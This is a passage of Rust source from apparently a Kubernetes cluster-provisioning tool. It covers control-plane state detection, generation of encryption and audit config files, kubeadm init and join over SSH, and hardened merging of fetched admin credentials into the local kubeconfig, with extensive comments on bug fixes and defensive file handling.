        remote::ssh_check(target, &format!("test -f {marker}")),
        || remote::ssh_check(target, health),
        12,
        std::time::Duration::from_secs(5),
    )
}

/// What a host's control plane actually IS, as opposed to what the presence
/// of one file suggests.
///
/// **BUG FOUND (2026-12-05).** `kubeadm_init` decided "this node is already
/// initialised" from `test -f /etc/kubernetes/admin.conf`. That file is
/// written by kubeadm's `kubeconfig` phase, which runs BEFORE
/// `wait-control-plane`, `upload-certs` and `addon/*` — so an init that died
/// at `wait-control-plane` (the exact failure `dist/delonix-cri.service`
/// records from 2026-08-16, four static pods killed at once by the service
/// cgroup) left the file behind, and the NEXT `cluster apply` went straight to
/// `recover_join_info` on a cluster that had never come up. Three states,
/// three different right answers, were being read as two.
///
/// Kubernetes is unambiguous about the remedy and it is not "try again":
/// «To run `kubeadm init` again, you must first tear down the cluster», with
/// `kubeadm reset` plus the iptables/IPVS, `/etc/cni/net.d` and `$HOME/.kube`
/// cleanup that reset explicitly does not do. That is `cluster reset`
/// ([`cmd_reset`]), which is the other half of this fix: naming a dirty state
/// is only useful if there is a command that resolves it.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum ControlPlaneState {
    /// No `admin.conf`: nothing has run here. `kubeadm init` is correct.
    Fresh,
    /// `admin.conf` AND an API server that answers `/readyz`. Already
    /// initialised; recover the join material and carry on.
    Ready,
    /// `admin.conf` present and the API server never answered. Refused by
    /// name — see [`ControlPlaneState::Dirty`]'s only call site.
    Dirty,
}

/// Probes a host for [`ControlPlaneState`], waiting up to `settle` for an API
/// server that may still be starting.
///
/// The wait is what keeps this from turning a slow boot into a false `Dirty`:
/// a control plane that comes back after a reboot takes tens of seconds to
/// answer, and `cluster apply` is exactly the command someone re-runs then.
/// A bounded wait distinguishes "still coming up" from "never came up"; no
/// wait at all would only have moved the dishonesty somewhere else.
fn control_plane_state(cp1: &SshTarget, settle: Duration) -> ControlPlaneState {
    // The probe, the retry and the three answers are `classify_prior_kubeadm`'s
    // — the same PURE classifier the join path uses, so there is one mechanism
    // in this file and not two that could drift apart. This wrapper does the
    // two things that are specific to the control plane: it turns `settle` (a
    // duration, which is what the caller of `cluster apply` reasons in) into
    // the attempts/pause pair, and it renames the three answers for a reader
    // who is looking at an API server rather than at a kubelet.
    const PAUSE: Duration = Duration::from_secs(5);
    let attempts = u32::try_from(settle.as_secs() / PAUSE.as_secs())
        .unwrap_or(u32::MAX)
        .max(1);
    classify_prior_kubeadm(
        remote::ssh_check(cp1, &format!("test -f {KUBEADM_INIT_MARKER}")),
        || remote::ssh_check(cp1, KUBEADM_INIT_HEALTH),
        attempts,
        PAUSE,
    )
    .into()
}

/// The three answers, renamed for a reader looking at an API server. Written
/// as a conversion and not inlined above so that it can be ASSERTED: which of
/// the three a probe result maps onto is the whole of the 2026-12-05 bug —
/// `Healthy` reading as `Dirty` would refuse every healthy cluster, and
/// `Broken` reading as `Ready` would restore the bug this closed, building a
/// cluster on a control plane that never came up. Neither is visible from a
/// type check.
impl From<PriorKubeadm> for ControlPlaneState {
    fn from(prior: PriorKubeadm) -> Self {
        match prior {
            PriorKubeadm::Fresh => ControlPlaneState::Fresh,
            PriorKubeadm::Healthy => ControlPlaneState::Ready,
            PriorKubeadm::Broken => ControlPlaneState::Dirty,
        }
    }
}

/// Is the API server on this host ALREADY reading the files we just installed?
///
/// Asked because of a dishonesty this phase would otherwise ship. The three
/// files are named by `apiServer.extraArgs`, and those args reach the API
/// server through the static pod manifest that `kubeadm init` GENERATES. On a
/// cluster that is already up, this apply installs the files and changes
/// nothing else: the manifest was written before these flags existed, so the
/// Secrets stay in plaintext, the namespaces stay `privileged`, and nothing is
/// audited — while the step above would have printed «a new secretbox key,
/// installed» and read as a cluster that had just been hardened.
///
/// Three answers, not two, and the middle one is the point:
/// * no manifest at all — nothing has been initialised here, so the flags
///   arrive with the init that follows. Nothing to say.
/// * a manifest that names the encryption config — in force. Nothing to say.
/// * a manifest that does NOT name it — the files are on disk and inert, and
///   the operator has to be told, because no other symptom will tell them.
fn apiserver_reads_the_security_files(cp1: &SshTarget) -> Option<bool> {
    const MANIFEST: &str = "/etc/kubernetes/manifests/kube-apiserver.yaml";
    if !remote::ssh_check(cp1, &format!("test -f {MANIFEST}")) {
        return None;
    }
    Some(remote::ssh_check(
        cp1,
        &format!("grep -q -- --encryption-provider-config= {MANIFEST}"),
    ))
}

/// secretbox wants a 32-byte key. Not a parameter: a shorter one is rejected
/// by the API server at startup, which is a crash-looping control plane.
const ENCRYPTION_KEY_BYTES: usize = 32;

/// The key's name inside the `EncryptionConfiguration`. Numbered because the
/// documented rotation procedure works by ADDING a key — `delonix-key-2` first
/// in the list, `delonix-key-1` kept second until every Secret has been
/// rewritten — so the name has to leave room for a successor.
const ENCRYPTION_KEY_NAME: &str = "delonix-key-1";

/// The three files every control-plane host must hold BEFORE `kubeadm init`,
/// and before any `kubeadm join --control-plane`.
///
/// They are rendered ONCE, here, and installed byte-identically on every
/// control plane. For the admission config and the audit policy that is merely
/// tidy. For the encryption config it is the correctness property of the whole
/// feature: every API server reads and writes the SAME etcd, so two control
/// planes with different keys give a cluster where a Secret written through
/// one API server cannot be read through the other — intermittently, depending
/// on which one the load balancer picked, which is the worst possible shape
/// for the bug to take.
struct ControlPlaneSecurityFiles {
    encryption_config: String,
    admission_config: String,
    audit_policy: String,
    /// True when the encryption config came off cp1 instead of being made
    /// here. Reported to the operator, because «reused» and «generated» are
    /// the difference between a re-apply that kept the cluster's Secrets
    /// readable and one that did not.
    encryption_key_reused: bool,
}

/// 32 bytes from `/dev/urandom`, standard base64.
///
/// `/dev/urandom` directly and no `rand`/`getrandom` crate, which is this
/// repo's existing precedent for key material (`scaffold::random_key_32`,
/// `node_enroll`). No fallback: a key that is not random is worse than a
/// failed apply, because the failed apply is visible.
fn new_encryption_key() -> Result<String> {
    use base64::Engine;
    use std::io::Read;
    let mut bytes = [0u8; ENCRYPTION_KEY_BYTES];
    std::fs::File::open("/dev/urandom")
        .and_then(|mut f| f.read_exact(&mut bytes))
        .map_err(|e| {
            Error::Invalid(format!(
                "{}: {e}",
                super::po::t("reading /dev/urandom for the encryption key")
            ))
        })?;
    Ok(base64::engine::general_purpose::STANDARD.encode(bytes))
}

/// Does this text hold a usable `EncryptionConfiguration` — one with an actual
/// key in it?
///
/// Parsed, not grepped. `contains("EncryptionConfiguration")` is satisfied by
/// the word appearing in a comment, in a half-written file, or in a document
/// whose `keys` list is empty; and the decision this answers is whether to
/// KEEP the file or generate a new key, where a wrong «keep» is a control
/// plane that will not start and a wrong «generate» makes every Secret already
/// in etcd undecipherable. So the check walks to the key and requires it to be
/// there and non-empty.
pub(crate) fn holds_an_encryption_key(text: &str) -> bool {
    let Ok(doc) = serde_yaml::from_str::<serde_yaml::Value>(text) else {
        return false;
    };
    if doc.get("kind").and_then(|k| k.as_str()) != Some("EncryptionConfiguration") {
        return false;
    }
    let Some(resources) = doc.get("resources").and_then(|r| r.as_sequence()) else {
        return false;
    };
    resources.iter().any(|entry| {
        entry
            .get("providers")
            .and_then(|p| p.as_sequence())
            .is_some_and(|providers| {
                providers.iter().any(|provider| {
                    provider
                        .get("secretbox")
                        .and_then(|sb| sb.get("keys"))
                        .and_then(|k| k.as_sequence())
                        .is_some_and(|keys| {
                            keys.iter().any(|key| {
                                key.get("secret")
                                    .and_then(|s| s.as_str())
                                    .is_some_and(|s| !s.trim().is_empty())
                            })
                        })
                })
            })
    })
}

/// cp1's existing encryption config, or `None` to mean «make a new key».
///
/// cp1 is the source of truth and not a local state file, which is the same
/// doctrine the rest of this engine's idempotency runs on: the HOST is the
/// state. It also happens to be the only answer that is right — a key cached
/// on the operator's laptop is a key the next operator does not have, and a
/// key regenerated because the laptop changed is every Secret in the cluster
/// lost.
///
/// Every failure reads as `None` deliberately EXCEPT one: an unreadable or
/// malformed file on a host that already has a cluster. That case is caught by
/// the caller, which only generates when the control plane is not yet
/// initialised.
fn remote_encryption_config(cp1: &SshTarget) -> Option<String> {
    let path = kubeadm_config::ENCRYPTION_CONFIG_PATH;
    if !remote::ssh_check(cp1, &format!("test -s {path}")) {
        return None;
    }
    // stdout ONLY, and never logged or included in an error: this file IS the
    // key. Same reasoning as `fetch_kubeconfig`'s `cat admin.conf`.
    let text = remote::ssh_run_stdout(cp1, &format!("cat {path}")).ok()?;
    holds_an_encryption_key(&text).then_some(text)
}

/// Renders the three files, reusing cp1's encryption key when it has one.
fn control_plane_security_files(cp1: &SshTarget) -> Result<ControlPlaneSecurityFiles> {
    let existing = remote_encryption_config(cp1);
    let encryption_key_reused = existing.is_some();
    let encryption_config = match existing {
        Some(text) => text,
        None => {
            kubeadm_config::render_encryption_config(ENCRYPTION_KEY_NAME, &new_encryption_key()?)?
        }
    };
    Ok(ControlPlaneSecurityFiles {
        encryption_config,
        admission_config: kubeadm_config::render_admission_config()?,
        audit_policy: kubeadm_config::render_audit_policy()?,
        encryption_key_reused,
    })
}

/// The remote install script. Pure and separate so the modes are a unit test
/// and not a thing to read carefully: the encryption config at 0600 in a 0700
/// directory is the difference between a key only root can read and a key any
/// local user on the node can read, and `install -d` is what makes that true
/// on a directory that ALREADY exists (plain `mkdir -p` leaves an existing
/// directory's mode alone).
///
/// `&&`-chained, never `set -e`: this string is run inside
/// `staged_install_script`'s `{ ... }; rc=$?; rm -rf {dir}` wrapper, and
/// `set -e` would exit the shell on the first failure WITHOUT reaching the
/// cleanup. It must also not end in `|| true`, which is how a failed
/// `kubeadm reset` once reported a clean host (B9's sibling defect).
fn security_files_install_script(dir: &str) -> String {
    format!(
        "install -d -m 0700 {enc_dir} && \
         install -d -m 0755 {adm_dir} {pol_dir} && \
         install -d -m 0700 {log_dir} && \
         install -m 0600 {dir}/encryption-config.yaml {enc} && \
         install -m 0644 {dir}/admission-control.yaml {adm} && \
         install -m 0644 {dir}/audit-policy.yaml {pol}",
        enc_dir = kubeadm_config::ENCRYPTION_CONFIG_DIR,
        adm_dir = kubeadm_config::ADMISSION_CONFIG_DIR,
        pol_dir = kubeadm_config::AUDIT_POLICY_DIR,
        log_dir = kubeadm_config::AUDIT_LOG_DIR,
        enc = kubeadm_config::ENCRYPTION_CONFIG_PATH,
        adm = kubeadm_config::ADMISSION_CONFIG_PATH,
        pol = kubeadm_config::AUDIT_POLICY_PATH,
    )
}

/// Puts the three files on one control-plane host.
fn install_control_plane_security_files(
    target: &SshTarget,
    label: &str,
    files: &ControlPlaneSecurityFiles,
) -> Result<()> {
    // `write_private_temp` for all three, not just the key: the admission
    // config and the audit policy are not secret, but the local staging path
    // being this operation's own rather than a guessable `/tmp` name is what
    // stops another local user pre-planting a symlink and having the scp
    // write somewhere else. Same defence as the kubeadm config's.
    let local: Vec<(String, &str)> = vec![
        (
            files.encryption_config.clone(),
            "delonix-encryption-config.yaml",
        ),
        (
            files.admission_config.clone(),
            "delonix-admission-control.yaml",
        ),
        (files.audit_policy.clone(), "delonix-audit-policy.yaml"),
    ];
    let mut temps: Vec<PathBuf> = Vec::new();
    for (text, name) in &local {
        match delonix_state::write_private_temp(name, text.as_bytes()) {
            Ok(p) => temps.push(p),
            Err(e) => {
                for t in &temps {
                    let _ = std::fs::remove_file(t);
                }
                return Err(Error::Invalid(format!(
                    "[{label}] {}: {e}",
                    super::po::t("writing the control-plane security files locally")
                )));
            }
        }
    }
    let outcome = stage_files_and_install(
        target,
        &[
            (temps[0].as_path(), "encryption-config.yaml"),
            (temps[1].as_path(), "admission-control.yaml"),
            (temps[2].as_path(), "audit-policy.yaml"),
        ],
        security_files_install_script,
    );
    for t in &temps {
        let _ = std::fs::remove_file(t);
    }
    outcome.map(|_| ()).map_err(|e| {
        Error::Invalid(format!(
            "[{label}] {}: {e}",
            super::po::t("installing the control-plane security files")
        ))
    })
}

fn kubeadm_init(
    cp1: &SshTarget,
    label: &str,
    endpoint: &str,
    spec: &ClusterSpec,
    etcd_endpoints: &[String],
) -> Result<JoinInfo> {
    match control_plane_state(cp1, Duration::from_secs(60)) {
        ControlPlaneState::Ready => return recover_join_info(cp1),
        ControlPlaneState::Dirty => {
            return Err(Error::Invalid(super::po::tf(
                "[{label}] this host has /etc/kubernetes/admin.conf but its API server never \
                 answered /readyz — a `kubeadm init` that died partway (the file is written \
                 before the control plane is up), not a cluster this run can continue. \
                 Kubernetes requires a teardown before `kubeadm init` can run again: \
                 `delonix cluster reset -f <manifest>` (add `{label}` to reset only this \
                 host), then re-run this apply. Look first with `journalctl -u kubelet` and \
                 `systemctl status delonix-cri` on the host — resetting discards the evidence",
                &[("label", label)],
            )));
        }
        ControlPlaneState::Fresh => {}
    }
    // EVERY cluster is initialised from a rendered `--config` now; there is no
    // flat-flag branch below any more. The five flags it replaced map
    // one-for-one onto fields (see `kubeadm_config`'s module header), and
    // `--upload-certs` stays a flag because it asks for an action, not for a
    // property of the cluster.
    //
    // Why the default path gave up its flags: a `KubeletConfiguration`, a Pod
    // Security `AdmissionConfiguration`, encryption at rest and an audit
    // policy are all kubeadm CONFIGURATION and none of them is expressible as
    // a flag. Keeping a flag path for the default cluster would have meant
    // every one of those features being either written twice or — the failure
    // this actually produces — written once and silently missing from
    // whichever path the operator was on.
    //
    // The kube-proxy mode is taken from the resolved PLAN, never from the raw
    // spec field: the plan is where "the operator did not choose" became a
    // value, and reading the raw field here would be a second place that
    // decides the same thing.
    let nodes = spec
        .control_plane
        .count()
        .saturating_add(spec.workers.count());
    let kube_proxy = network_plan(spec, nodes)
        .map(|p| p.kube_proxy)
        .unwrap_or("iptables");
    // The SAME resolution as the flat-flag path below, for the same reason:
    // `ClusterConfiguration.kubernetesVersion` is validated by kubeadm with
    // the identical semver rule that refused `v1.34` on the command line.
    // Read ONCE, used by both the `--config` path below and the flat-flag
    // path further down, so the two cannot resolve the same request
    // differently — the exact divergence `kubeadm_config`'s own doc-comment
    // records having shipped.
    let installed = remote_kubeadm_version(cp1);
    let kubeadm_version = kubeadm_version_arg(spec.k8s_version.as_deref(), installed.as_deref());
    let init_cfg = kubeadm_config::InitConfig {
        k8s_version: kubeadm_version.as_deref(),
        control_plane_endpoint: endpoint,
        pod_subnet: &spec.pod_subnet,
        service_subnet: &spec.service_subnet,
        cri_socket: DELONIX_CRI_SOCKET,
        etcd_endpoints,
        kube_proxy,
    };
    let yaml = kubeadm_config::render_init_config(&init_cfg)?;
    // `write_private_temp`, not `fs::write` to a pid-derived name: `/tmp` is
    // world-writable and the name was guessable, so another local user could
    // pre-plant a symlink there and redirect the write, or simply read the
    // cluster's init configuration while it sat at the ambient umask.
    let tmp = delonix_state::write_private_temp("delonix-kubeadm-config.yaml", yaml.as_bytes())
        .map_err(|e| {
            Error::Invalid(format!(
                "{}: {e}",
                super::po::t("writing local kubeadm-config.yaml")
            ))
        })?;
    // Same reasoning as the local `write_private_temp` right above, applied
    // to the REMOTE side: `stage_and_install` picks a path of this
    // operation's own instead of the guessable `/tmp/delonix-kubeadm-config.yaml`.
    let outcome = stage_and_install(cp1, &tmp, "delonix-kubeadm-config.yaml", |staged| {
        format!(
            "mkdir -p /etc/kubernetes && \
             mv {staged} /etc/kubernetes/kubeadm-config.yaml && \
             kubeadm init --config=/etc/kubernetes/kubeadm-config.yaml --upload-certs"
        )
    });
    let _ = std::fs::remove_file(&tmp);
    let out = outcome.map_err(|e| Error::Invalid(format!("[{label}] kubeadm init: {e}")))?;
    parse_join_info(&out)
}

fn recover_join_info(cp1: &SshTarget) -> Result<JoinInfo> {
    let join_cmd = remote::ssh_run(cp1, "kubeadm token create --print-join-command")?;
    let token = extract_after(&join_cmd, "--token ")
        .ok_or_else(|| Error::Invalid(super::po::t("no --token in the join-command").into()))?;
    let ca_cert_hash =
        extract_after(&join_cmd, "--discovery-token-ca-cert-hash ").ok_or_else(|| {
            Error::Invalid(
                super::po::t("no --discovery-token-ca-cert-hash in the join-command").into(),
            )
        })?;
    let cert_key_out = remote::ssh_run(cp1, "kubeadm init phase upload-certs --upload-certs")?;
    let certificate_key = extract_after(&cert_key_out, "Using certificate key:\n").or_else(|| {
        // alternative format (single line "certificate key: <hex>") depending on the version.
        extract_after(&cert_key_out, "certificate key:")
    });
    JoinInfo {
        token,
        ca_cert_hash,
        certificate_key,
    }
    .check()
}

/// Extracts from the kubeadm init/join output: `token`/`discovery-token-ca-cert-hash`
/// come from `--flag value`; `certificate-key` likewise. Pure function, tested with
/// a real output sample.
fn parse_join_info(output: &str) -> Result<JoinInfo> {
    let token = extract_after(output, "--token ").ok_or_else(|| {
        Error::Invalid(
            super::po::t("could not extract --token from the kubeadm init output").into(),
        )
    })?;
    let ca_cert_hash =
        extract_after(output, "--discovery-token-ca-cert-hash ").ok_or_else(|| {
            Error::Invalid(
                super::po::t(
                    "could not extract --discovery-token-ca-cert-hash from the kubeadm init output",
                )
                .into(),
            )
        })?;
    let certificate_key = extract_after(output, "--certificate-key ");
    JoinInfo {
        token,
        ca_cert_hash,
        certificate_key,
    }
    .check()
}

fn extract_after(text: &str, marker: &str) -> Option<String> {
    let idx = text.find(marker)?;
    let rest = &text[idx + marker.len()..];
    let value = rest.split_whitespace().next()?;
    Some(value.trim_end_matches('\\').to_string())
}

/// `endpoint` as `kubeadm join` expects it: `host:port`. `valid_endpoint`
/// explicitly accepts `host[:port]` (and `kubeadm_init` interpolates it
/// as-is into `--control-plane-endpoint=`, which takes host or host:port),
/// but this used to unconditionally append `:6443` — a `controlPlaneEndpoint`
/// WITH an explicit non-default port (a real HA setup: an LB/VIP not on
/// 6443) produced `kubeadm join host:8443:6443`, a malformed address, and
/// every control-plane/worker join failed. Only append the default port
/// when the endpoint doesn't already carry one — `valid_endpoint`'s
/// charset has no `[`/`]`, so IPv6 literals can't appear here and a bare
/// `:` unambiguously means "port already present".
fn endpoint_with_default_port(endpoint: &str, default_port: u16) -> String {
    if endpoint.contains(':') {
        endpoint.to_string()
    } else {
        format!("{endpoint}:{default_port}")
    }
}

fn kubeadm_join(
    target: &SshTarget,
    label: &str,
    endpoint: &str,
    info: &JoinInfo,
    as_control_plane: bool,
) -> Result<()> {
    match prior_kubeadm(target, KUBEADM_JOIN_MARKER, KUBEADM_JOIN_HEALTH) {
        PriorKubeadm::Fresh => {}
        PriorKubeadm::Healthy => return Ok(()),
        PriorKubeadm::Broken => {
            return Err(Error::Invalid(super::po::tf(
                "[{label}] a kubeadm join already ran on {host} but its kubelet is not running — refusing to treat it as joined. Reset that node (`sudo kubeadm reset -f` on {host}) and apply again",
                &[("label", label), ("host", &target.host)],
            )))
        }
    }
    // Last hop before the shell: re-check even though the constructors did.
    if !valid_kubeadm_token(&info.token) || !valid_ca_cert_hash(&info.ca_cert_hash) {
        return Err(Error::Invalid(format!(
            "[{label}] refusing to run kubeadm join with a malformed token/hash"
        )));
    }
    let endpoint = endpoint_with_default_port(endpoint, 6443);
    let mut cmd = format!(
        "kubeadm join {endpoint} --token {} --discovery-token-ca-cert-hash {} \
         --cri-socket={DELONIX_CRI_SOCKET}",
        info.token, info.ca_cert_hash
    );
    if as_control_plane {
        let key = info.certificate_key.as_ref().ok_or_else(|| {
            Error::Invalid(format!(
                "[{label}] {}",
                super::po::t("no certificate-key available for a control-plane join")
            ))
        })?;
        if !valid_certificate_key(key) {
            return Err(Error::Invalid(format!(
                "[{label}] refusing to run kubeadm join with a malformed certificate key"
            )));
        }
        cmd.push_str(&format!(" --control-plane --certificate-key {key}"));
    }
    remote::ssh_run(target, &cmd)
        .map_err(|e| Error::Invalid(format!("[{label}] kubeadm join: {e}")))?;
    Ok(())
}

fn fetch_kubeconfig(
    cp1: &SshTarget,
    cluster_name: &str,
    takeover: ContextTakeover,
) -> Result<PathBuf> {
    let dir = state_root().join("clusters");
    std::fs::create_dir_all(&dir)?;
    let dest = dir.join(format!("{cluster_name}-kubeconfig.yaml"));

    // SECURITY: `/etc/kubernetes/admin.conf` holds cluster-admin credentials
    // (client-certificate-data + client-key-data). The old approach copied it to a
    // FIXED, PREDICTABLE path (`/tmp/delonix-admin.conf`) and made it world-readable
    // (chmod 644) for the window between the sudo `cp` and the unprivileged `scp` —
    // any local user on the control-plane host could read it, or pre-plant the file
    // so the `cp` (non-interactive, no `-i`) wrote into a file THEY already owned.
    // Reading it via `sudo cat` straight into the SSH session's stdout never touches
    // disk on the remote host at all — no temp file, no window, nothing to clean up.
    // stdout ONLY: `sudo`'s own warnings go to stderr and are not kubeconfig.
    let kubeconfig = remote::ssh_run_stdout(cp1, "cat /etc/kubernetes/admin.conf")?;
    // Defense in depth locally too: cluster-admin credentials shouldn't be readable
    // by other local users just because of the ambient umask. BUG FOUND (adversarial
    // re-audit): `fs::write` + a later `set_permissions` leaves a TOCTOU window — the
    // file is created at umask-default mode (664 under a common umask) for the
    // interval between `create()` and the `chmod` running, and a local
    // watcher/attacker can win that race.
    //
    // The first fix used `OpenOptions::mode(0o600)` with `create(true)`, which
    // closes that window but has a second, quieter hole: `mode()` applies only
    // when the file is CREATED. Re-running `cluster apply` over a kubeconfig
    // left by an older build — one written at 0644 — reopens it and rewrites the
    // credentials while the permissive mode stays exactly as it was. Writing a
    // fresh 0600 file and renaming it into place, which is what
    // `write_atomic_mode` does, gives the right mode every time regardless of
    // what was there before, replaces any symlink sitting at `dest` instead of
    // following it, and makes the update atomic so a crash cannot leave half a
    // kubeconfig behind.
    delonix_state::write_atomic_mode(&dest, kubeconfig.as_bytes(), Some(0o600))?;

    if let Some(home) = std::env::var_os("HOME") {
        let kube_dir = PathBuf::from(home).join(".kube");
        let kube_config = kube_dir.join("config");
        std::fs::create_dir_all(&kube_dir)?;
        merge_into_local_kubeconfig(&dest, cluster_name, &kube_config, takeover)?;
    }
    Ok(dest)
}

/// Merges a single-cluster `admin.conf` (from kubeadm — always names its
/// cluster/user/context `kubernetes`/`kubernetes-admin`/`kubernetes-admin@kubernetes`)
/// into `~/.kube/config`, so `kubectl` ends up with a context PER delonix
/// cluster instead of colliding on those fixed names.
///
/// BUG FIXED HERE: the old code only ever did a flat `fs::copy` the FIRST
/// time `~/.kube/config` didn't exist — a 2nd cluster silently got no entry
/// at all (the file already existed), and `kubectl` never had "all the
/// contexts of the created clusters", only ever the very first one.
///
/// Renames the 3 entries to `<cluster_name>` (cluster+context) /
/// `<cluster_name>-admin` (user) before merging, so distinct delonix
/// clusters never collide on kubeadm's fixed names. Re-running for the SAME
/// cluster name replaces its own 3 entries (idempotent), never duplicates.
/// `current-context` is only set to the new cluster on the FIRST ever write
/// (a fresh `~/.kube/config`) — an existing file's active context is left
/// alone, since silently redirecting `kubectl` for someone with other
/// clusters already configured would be surprising.
/// Builds a MINIMAL `clusters[]` entry, copying only the two fields kubeadm's
/// generated `admin.conf` is known to populate (the API server URL and the
/// inline CA cert) — never the raw fetched block. See the caller for why:
/// this is what stops a compromised control-plane host's admin.conf from
/// smuggling e.g. `insecure-skip-tls-verify: true` into the operator's
/// kubeconfig.
pub(crate) fn safe_cluster_entry(name: &str, raw: &serde_yaml::Value) -> serde_yaml::Value {
    use serde_yaml::Value;
    let mut cluster = serde_yaml::Mapping::new();
    if let Some(v) = raw.get("cluster").and_then(|c| c.get("server")) {
        cluster.insert(Value::from("server"), v.clone());
    }
    if let Some(v) = raw
        .get("cluster")
        .and_then(|c| c.get("certificate-authority-data"))
    {
        cluster.insert(Value::from("certificate-authority-data"), v.clone());
    }
    let mut m = serde_yaml::Mapping::new();
    m.insert(Value::from("name"), Value::from(name));
    m.insert(Value::from("cluster"), Value::Mapping(cluster));
    Value::Mapping(m)
}

/// Builds a MINIMAL `users[]` entry, copying only the inline client
/// certificate/key kubeadm's `admin.conf` is known to carry — never an
/// `exec:` auth-provider or any other field the raw fetched block might
/// contain. See `safe_cluster_entry`'s doc for the threat this closes.
pub(crate) fn safe_user_entry(name: &str, raw: &serde_yaml::Value) -> serde_yaml::Value {
    use serde_yaml::Value;
    let mut user = serde_yaml::Mapping::new();
    for key in ["client-certificate-data", "client-key-data"] {
        if let Some(v) = raw.get("user").and_then(|u| u.get(key)) {
            user.insert(Value::from(key), v.clone());
        }
    }
    let mut m = serde_yaml::Mapping::new();
    m.insert(Value::from("name"), Value::from(name));
    m.insert(Value::from("user"), Value::Mapping(user));
    Value::Mapping(m)
}

/// Whether the cluster being created takes over `current-context` in the
/// operator's kubeconfig.
///
/// A named type and not a fourth `bool` parameter: the functions that carry it
/// down (`apply_one`, `apply_ssh`) already take `wait_ready: bool`, and two
/// adjacent bools at a call site is precisely how the wrong one gets passed.
#[derive(Clone, Copy, PartialEq, Eq, Debug)]
pub(crate) enum ContextTakeover {
    /// Leave an already usable `current-context` pointing where it points —
    /// the default, and the invariant the multi-cluster test pins.
    Keep,
    /// Point `kubectl` at the cluster just created, even over a usable
    /// selection (`--use-context`).
    Switch,
}

fn merge_into_local_kubeconfig(
    source: &Path,
    cluster_name: &str,
    dest: &Path,
    takeover: ContextTakeover,
) -> Result<()> {
    use serde_yaml::Value;

    let read_yaml = |p: &Path| -> Result<Value> {
        let s = std::fs::read_to_string(p)?;
        serde_yaml::from_str(&s).map_err(|e| {
            Error::Invalid(format!(
                "{}: {e}",
                super::po::tf(
                    "malformed kubeconfig ({path})",
                    &[("path", &p.display().to_string())],
                )
            ))
        })
    };
    let as_seq = |v: &Value, key: &str| -> Vec<Value> {
        v.get(key)
            .and_then(|x| x.as_sequence())
            .cloned()
            .unwrap_or_default()
    };
    let entry_name = |v: &Value| -> Option<String> {
        v.get("name").and_then(|n| n.as_str()).map(str::to_string)
    };

    let src = read_yaml(source)?;
    let user_name = format!("{cluster_name}-admin");

    // BUG FIXED HERE (HIGH, found live by adversarial review): this used to
    // clone the fetched `clusters[0]`/`users[0]` entries VERBATIM (only their
    // `name` field got rewritten) into the operator's real ~/.kube/config.
    // `source` is `/etc/kubernetes/admin.conf` read straight off the remote
    // control-plane host over SSH — a kubeconfig `users[].user` block can
    // legally carry an `exec:` auth-provider (arbitrary LOCAL command
    // execution the next time `kubectl` uses this context) or a
    // `clusters[].cluster.insecure-skip-tls-verify: true`. If that host is
    // ever compromised post-provisioning, a planted admin.conf turns into
    // code execution on the OPERATOR's own machine the moment they next use
    // the merged context. Build fresh entries containing ONLY the fields
    // kubeadm's own generated admin.conf is known to carry — never clone the
    // raw fetched cluster/user blocks.
    let raw_clusters = as_seq(&src, "clusters");
    let raw_users = as_seq(&src, "users");
    let clusters = vec![safe_cluster_entry(
        cluster_name,
        raw_clusters.first().unwrap_or(&Value::Null),
    )];
    let users = vec![safe_user_entry(
        &user_name,
        raw_users.first().unwrap_or(&Value::Null),
    )];
    let mut contexts = as_seq(&src, "contexts");
    if let Some(ctx) = contexts.first_mut() {
        ctx["name"] = Value::String(cluster_name.to_string());
        ctx["context"]["cluster"] = Value::String(cluster_name.to_string());
        ctx["context"]["user"] = Value::String(user_name.clone());
    }

    let first_write = !dest.exists();
    let mut merged = if first_write {
        serde_yaml::from_str::<Value>(
            "apiVersion: v1\nkind: Config\npreferences: {}\nclusters: []\ncontexts: []\nusers: []\n",
        )
        .expect("static skeleton is valid")
    } else {
        read_yaml(dest)?
    };

    for (key, fresh) in [
        ("clusters", &clusters),
        ("contexts", &contexts),
        ("users", &users),
    ] {
        let mut existing = as_seq(&merged, key);
        let fresh_names: Vec<Option<String>> = fresh.iter().map(entry_name).collect();
        existing.retain(|e| !fresh_names.contains(&entry_name(e)));
        existing.extend(fresh.iter().cloned());
        merged[key] = Value::Sequence(existing);
    }
    // Point `kubectl` at this cluster when — and ONLY when — it is not already
    // pointed somewhere usable. Creating a second cluster must not yank the
    // context out from under someone working in the first (the invariant the
    // multi-cluster test pins); but leaving `current-context` unset, or aimed at
    // a context that is no longer in the file, is not a preference to protect —
    // it is a `kubectl` that answers `localhost:8080: connection refused`.
    //
    // Reported live: three contexts merged fine and `kubectl config
    // current-context` still said `current-context is not set`, so a bare
    // `kubectl get nodes` went to the default endpoint and failed with an error
    // that reads like a broken cluster and is a missing selection.
    let current_is_usable = merged
        .get("current-context")
        .and_then(Value::as_str)
        .filter(|c| !c.is_empty())
        .is_some_and(|current| {
            as_seq(&merged, "contexts")
                .iter()
                .any(|e| entry_name(e).as_deref() == Some(current))
        });
    // `--use-context` is the operator saying "and point kubectl here" — the one
    // case that may override a perfectly usable selection. Without it the
    // decision is exactly what it was.
    if first_write || !current_is_usable || takeover == ContextTakeover::Switch {
        merged["current-context"] = Value::String(cluster_name.to_string());
    }

    let out = serde_yaml::to_string(&merged).map_err(|e| {
        Error::Invalid(format!(
            "{}: {e}",
            super::po::t("failed to serialize the kubeconfig")
        ))
    })?;
    // Mode at creation, never write-then-chmod: this file holds cluster-admin
    // credentials, and `fs::write` would create it at the umask (0644 on a
    // default install) for the window before the `chmod` lands. Same fix
    // `fetch_kubeconfig` already carries a few functions up; this path had been
    // left on the old shape.
    delonix_state::write_atomic_mode(dest, out.as_bytes(), Some(0o600))?;
    for line in merge_report(
        &dest.display().to_string(),
        cluster_name,
        merged
            .get("current-context")
            .and_then(Value::as_str)
            .unwrap_or_default(),
    ) {
        println!("{line}");
    }
    Ok(())
}

/// What [`merge_into_local_kubeconfig`] reports once the file is written:
/// where the context landed, and — when `kubectl` did NOT move — the command
/// that moves it.
///
/// Pure and separate from the writing so the switch instruction is pinned by a
/// test rather than only seen by eye. That instruction is half of how a newly
/// created cluster becomes reachable by a bare `kubectl` (`--use-context` is
/// the other half), and it used to be buried mid-sentence inside the "stays
/// on" line, where a command is a command nobody copies.
fn merge_report(path: &str, cluster_name: &str, current: &str) -> Vec<String> {
    if current == cluster_name {
        return vec![super::po::tf(
            "merged into {path} as context '{ctx}' — kubectl now points here",
            &[("path", path), ("ctx", cluster_name)],
        )];
    }
    vec![
        // Say where kubectl still points, not just how to move it: the useful
        // fact is that this cluster is NOT the current one.
        super::po::tf(
